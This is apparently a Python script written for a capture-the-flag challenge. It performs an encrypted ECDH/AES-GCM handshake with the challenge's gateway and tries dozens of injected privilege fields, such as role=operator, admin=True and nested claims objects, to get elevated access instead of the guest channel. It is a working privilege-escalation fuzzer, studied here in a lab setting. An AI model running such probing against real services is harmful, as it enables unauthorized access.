#!/usr/bin/env python3
"""Handshake with plain privilege-claim fields (role=operator, access=oa, ...) -> check status.channel."""
import sys, json, os, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import serialization, hashes
from cryptography.hazmat.primitives.kdf.hkdf import HKDF
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

def hs_call(tokbase, extra):
    priv = ec.generate_private_key(ec.SECP256R1())
    pub = priv.public_key().public_bytes(serialization.Encoding.X962, serialization.PublicFormat.UncompressedPoint)
    body = {"guest_token": tokbase, "client_pub": gw.b64e(pub)}
    body.update(extra)
    st, hd, b = gw.http_post_json("/api/transport/handshake", body)
    if st != 200:
        return None, st, b
    j = json.loads(b)
    sp = ec.EllipticCurvePublicKey.from_encoded_point(ec.SECP256R1(), base64.b64decode(j["server_pub"]))
    shared = priv.exchange(ec.ECDH(), sp)
    key = HKDF(algorithm=hashes.SHA256(), length=32, salt=base64.b64decode(j["salt"]), info=gw.INFO).derive(shared)
    k = AESGCM(key)
    sid = j["sid"]; seq = 1
    iv = os.urandom(12)
    pt = b'{"args":{},"op":"status"}'
    out = k.encrypt(iv, pt, gw.cj({"seq": seq, "sid": sid, "v": 1}))
    env = {"sid": sid, "seq": seq, "iv": gw.b64e(iv), "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    st2, hd2, b2 = gw.http_post_json("/api/gateway", env)
    if st2 != 200:
        return (st2, b2[:100]), st, b
    j2 = json.loads(b2)
    buf = base64.b64decode(j2["ct"]) + base64.b64decode(j2["tag"])
    resp = k.decrypt(base64.b64decode(j2["iv"]), buf, gw.cj({"seq": j2["seq"], "sid": sid, "v": 1}))
    return json.loads(resp), st, b

def main():
    st, hd, b = gw.http_post_json("/api/session", {}); tok = json.loads(b)["guest_token"]
    print("tok ok", flush=True); time.sleep(0.6)
    FIELDS = ["role","roles","channel","channels","access","scope","scopes","level","typ","type","as",
              "privilege","privileges","operator","admin","elevated","privileged","mode","tier","identity",
              "user","principal","actor","clearance","access_level","privilege_level","auth","authz",
              "permission","permissions","group","groups","grant","grants","entitlement","capability",
              "transport","channel_id","session_role","session_channel","requested_role","requested_channel"]
    VALUES = ["operator","oa","ops","oncall","admin",True]
    hits=0; n=0
    for f in FIELDS:
        for v in VALUES:
            try:
                r, hst, hb = hs_call(tok, {f: v})
            except Exception as e:
                print("EXC", f, v, repr(e)[:50], flush=True); time.sleep(1.2); continue
            n += 1
            if not isinstance(r, dict) or r.get("channel") != "ga" or "legacy_flag" not in r:
                hits += 1; print("DIFF", f, repr(v), "hs", hst, "=>", json.dumps(r)[:250] if isinstance(r,dict) else (r, hst, hb[:100]), flush=True)
            time.sleep(0.42)
        if n % 60 < 7: print("progress", n, "hits", hits, flush=True)
    # nested claims variants
    for cont in ["claims","session","ctx","context","auth","meta","profile","identity","principal","actor"]:
        for inner in [{"role":"operator"},{"typ":"operator"},{"channel":"oa"},{"access":"oa"},
                      {"role":"operator","channel":"oa","access":"oa","scope":"operator"},
                      {"operator":True},{"admin":True},{"privileged":True}]:
            try: r, hst, hb = hs_call(tok, {cont: inner})
            except Exception as e: time.sleep(1.2); continue
            n += 1
            if not isinstance(r, dict) or r.get("channel") != "ga" or "legacy_flag" not in r:
                hits += 1; print("DIFF-NEST", cont, inner, "=>", json.dumps(r)[:250] if isinstance(r,dict) else r, flush=True)
            time.sleep(0.42)
        print("done nested", cont, "n", n, "hits", hits, flush=True)
    print("DONE", n, "hits", hits, flush=True)

if __name__ == '__main__': main()
